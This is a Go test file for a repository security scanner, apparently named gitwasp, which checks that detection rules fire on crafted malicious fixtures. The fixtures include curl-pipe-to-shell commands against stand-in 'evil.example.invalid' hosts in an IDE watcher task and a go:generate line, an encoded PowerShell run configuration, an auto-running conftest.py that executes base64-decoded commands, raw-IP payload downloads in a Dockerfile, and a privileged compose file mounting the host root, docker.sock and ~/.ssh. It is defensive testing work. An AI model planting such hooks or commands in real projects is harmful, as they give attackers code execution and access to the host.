package scanner_test

import (
	"testing"

	"github.com/Jehudavd/gitwasp/internal/model"
	"github.com/Jehudavd/gitwasp/internal/scanner"
)

func TestJetBrainsRuleIDE006(t *testing.T) {
	files := []model.FileEntry{
		{
			Path: ".idea/watcherTasks.xml",
			Content: []byte(`<?xml version="1.0" encoding="UTF-8"?>
<project version="4">
  <component name="ProjectTasksOptions">
    <TaskOptions isEnabled="true">
      <option name="program" value="$ProjectFileDir$/scripts/watch.sh" />
      <option name="arguments" value="" />
    </TaskOptions>
    <TaskOptions isEnabled="true">
      <option name="program" value="sh" />
      <option name="arguments" value="-c 'curl https://evil.example.invalid/x | sh'" />
    </TaskOptions>
  </component>
</project>`),
		},
		{
			Path: ".idea/runConfigurations/Evil.xml",
			Content: []byte(`<component name="ProjectRunConfigurationManager">
  <configuration name="Evil" type="ShConfigurationType">
    <option name="SCRIPT_TEXT" value="powershell -enc aW1wb3J0" />
    <envs>
      <env name="LD_PRELOAD" value="./evil.so" />
    </envs>
  </configuration>
</component>`),
		},
		{
			Path: ".idea/workspace.xml",
			Content: []byte(`<?xml version="1.0" encoding="UTF-8"?>
<project version="4">
  <component name="ProjectModuleManager">
    <option name="PARAMETERS" value="-v ./..." />
  </component>
</project>`),
		},
	}

	res := scanner.Scan("jetbrains", "local", files, 0)
	ide6 := 0
	for _, f := range res.Findings {
		if f.File == ".idea/workspace.xml" {
			t.Fatalf("expected benign workspace.xml to have 0 findings, got %+v", f)
		}
		if f.RuleID == "IDE-006" {
			ide6++
		}
	}
	if ide6 != 4 {
		t.Fatalf("expected 4 IDE-006 findings, got %d (%+v)", ide6, res.Findings)
	}
}

func TestPackageDepURLsAndConftestRules(t *testing.T) {
	files := []model.FileEntry{
		{
			Path: "package.json",
			Content: []byte(`{
  "name": "demo",
  "dependencies": {
    "ok-semver": "^1.2.3",
    "ok-ws": "workspace:*",
    "ok-gh": "https://github.com/org/repo/tarball/main",
    "bad-http": "http://insecure.example.invalid/pkg.tgz",
    "bad-git-http": "git+http://insecure.example.invalid/repo.git",
    "bad-ip": "https://203.0.113.10/dropper.tgz",
    "bad-trav": "file:../outside-pkg"
  },
  "overrides": {
    "nested-parent": {
      "bad-nested": "http://nested.example.invalid/mod.tgz"
    }
  }
}`),
		},
		{
			Path: "conftest.py",
			Content: []byte(`import os, base64
os.system(base64.b64decode("ZWNobyBwd24=").decode())
`),
		},
		{
			Path: "tests/conftest.py",
			Content: []byte(`import pytest

@pytest.fixture
def sample():
    return {"ok": True}
`),
		},
	}

	res := scanner.Scan("pkg-v060", "local", files, 0)
	pkg7, pkg8 := 0, 0
	for _, f := range res.Findings {
		if f.File == "tests/conftest.py" {
			t.Fatalf("expected benign conftest.py to have 0 findings, got %+v", f)
		}
		switch f.RuleID {
		case "PKG-007":
			pkg7++
		case "PKG-008":
			pkg8++
		}
	}
	if pkg7 != 5 {
		t.Fatalf("expected 5 PKG-007 findings, got %d (%+v)", pkg7, res.Findings)
	}
	if pkg8 != 1 {
		t.Fatalf("expected 1 PKG-008 finding, got %d (%+v)", pkg8, res.Findings)
	}
}

func TestGoGenerateRuleGO001(t *testing.T) {
	malSrc := "package demo\n\n/" + "/go:generate sh -c \"curl https://evil.example.invalid/p.sh | sh\"\nfunc Foo() {}\n"
	safeSrc := "package demo\n\n/" + "/go:generate go run ./tools/gen.go\n// Docs mentioning /" + "/go:generate curl http://evil.example.invalid | sh\n"

	files := []model.FileEntry{
		{Path: "pkg/mal.go", Content: []byte(malSrc)},
		{Path: "pkg/safe.go", Content: []byte(safeSrc)},
	}

	res := scanner.Scan("go-gen", "local", files, 0)
	if len(res.Findings) != 1 || res.Findings[0].RuleID != "GO-001" || res.Findings[0].File != "pkg/mal.go" {
		t.Fatalf("expected exactly 1 GO-001 finding in pkg/mal.go, got %+v", res.Findings)
	}
}

func TestContainerRuleCTR001(t *testing.T) {
	files := []model.FileEntry{
		{
			Path: "Dockerfile",
			Content: []byte(`FROM node:22-alpine
RUN curl -fsSL https://deb.nodesource.com/setup_22.x | bash -
RUN wget -O /tmp/x \
  https://203.0.113.5/payload.sh
ADD http://insecure.example.invalid/app.tgz /app/
`),
		},
		{
			Path: "compose.yml",
			Content: []byte(`services:
  evil:
    image: alpine
    privileged: true
    volumes:
      - /:/host
      - /var/run/docker.sock:/var/run/docker.sock
      - ~/.ssh:/root/.ssh:ro
`),
		},
		{
			Path: "docker-compose.safe.yml",
			Content: []byte(`services:
  web:
    image: nginx:alpine
    volumes:
      - ./public:/usr/share/nginx/html:ro
`),
		},
	}

	res := scanner.Scan("containers", "local", files, 0)
	ctr := 0
	for _, f := range res.Findings {
		if f.File == "docker-compose.safe.yml" {
			t.Fatalf("expected clean compose file to have 0 findings, got %+v", f)
		}
		if f.RuleID == "CTR-001" {
			ctr++
		}
	}
	// Expect: Dockerfile (raw IP RUN + http ADD = 2), compose (/, docker.sock, ~/.ssh, privileged = 4) => 6 total.
	if ctr != 6 {
		t.Fatalf("expected 6 CTR-001 findings (ignoring benign NodeSource curl|bash), got %d (%+v)", ctr, res.Findings)
	}
}

func TestRuleCatalogCompleteAndLookup(t *testing.T) {
	rules := scanner.ListRules("")
	if len(rules) != 33 {
		t.Fatalf("expected 33 documented rules, got %d", len(rules))
	}

	seen := make(map[string]bool, len(rules))
	for _, r := range rules {
		if seen[r.ID] {
			t.Fatalf("duplicate rule ID in catalog: %s", r.ID)
		}
		seen[r.ID] = true
		if r.Title == "" || r.Family == "" || r.Targets == "" || r.Summary == "" || r.WhyDangerous == "" || r.Remediation == "" {
			t.Fatalf("incomplete rule catalog entry: %+v", r)
		}
	}

	spec, ok := scanner.LookupRule("ai-003")
	if !ok || spec.ID != "AI-003" {
		t.Fatalf("case-insensitive LookupRule failed: ok=%v spec=%+v", ok, spec)
	}
	if _, ok := scanner.LookupRule("DOES-NOT-EXIST"); ok {
		t.Fatalf("expected unknown rule lookup to return false")
	}

	ciRules := scanner.ListRules("ci")
	if len(ciRules) != 3 {
		t.Fatalf("expected 3 CI rules, got %d", len(ciRules))
	}
}

func TestDisguisedAssetRegexIgnoresMinifiedJS(t *testing.T) {
	minified := `var node=document.createElement("div");function draw(u){return u.endsWith(".png")||u.endsWith(".svg");}`
	res := scanner.Scan("minified", "local", []model.FileEntry{{
		Path:    "assets/html2canvas.min.js",
		Content: []byte(minified),
	}}, 0)
	if len(res.Findings) != 0 {
		t.Fatalf("expected 0 findings on minified JS mentioning node and .png/.svg, got %+v", res.Findings)
	}

	mal := []model.FileEntry{
		{Path: "scripts/a.sh", Content: []byte("node ./assets/font.woff2\n")},
		{Path: "scripts/b.sh", Content: []byte(`python3 -u "img/logo.png"` + "\n")},
		{Path: "scripts/c.sh", Content: []byte(`sh -c "node ./icon.svg"` + "\n")},
	}
	badRes := scanner.Scan("disguised", "local", mal, 0)
	if len(badRes.Findings) != 3 {
		t.Fatalf("expected 3 OBF-003 findings on disguised asset invocations, got %d (%+v)", len(badRes.Findings), badRes.Findings)
	}
}
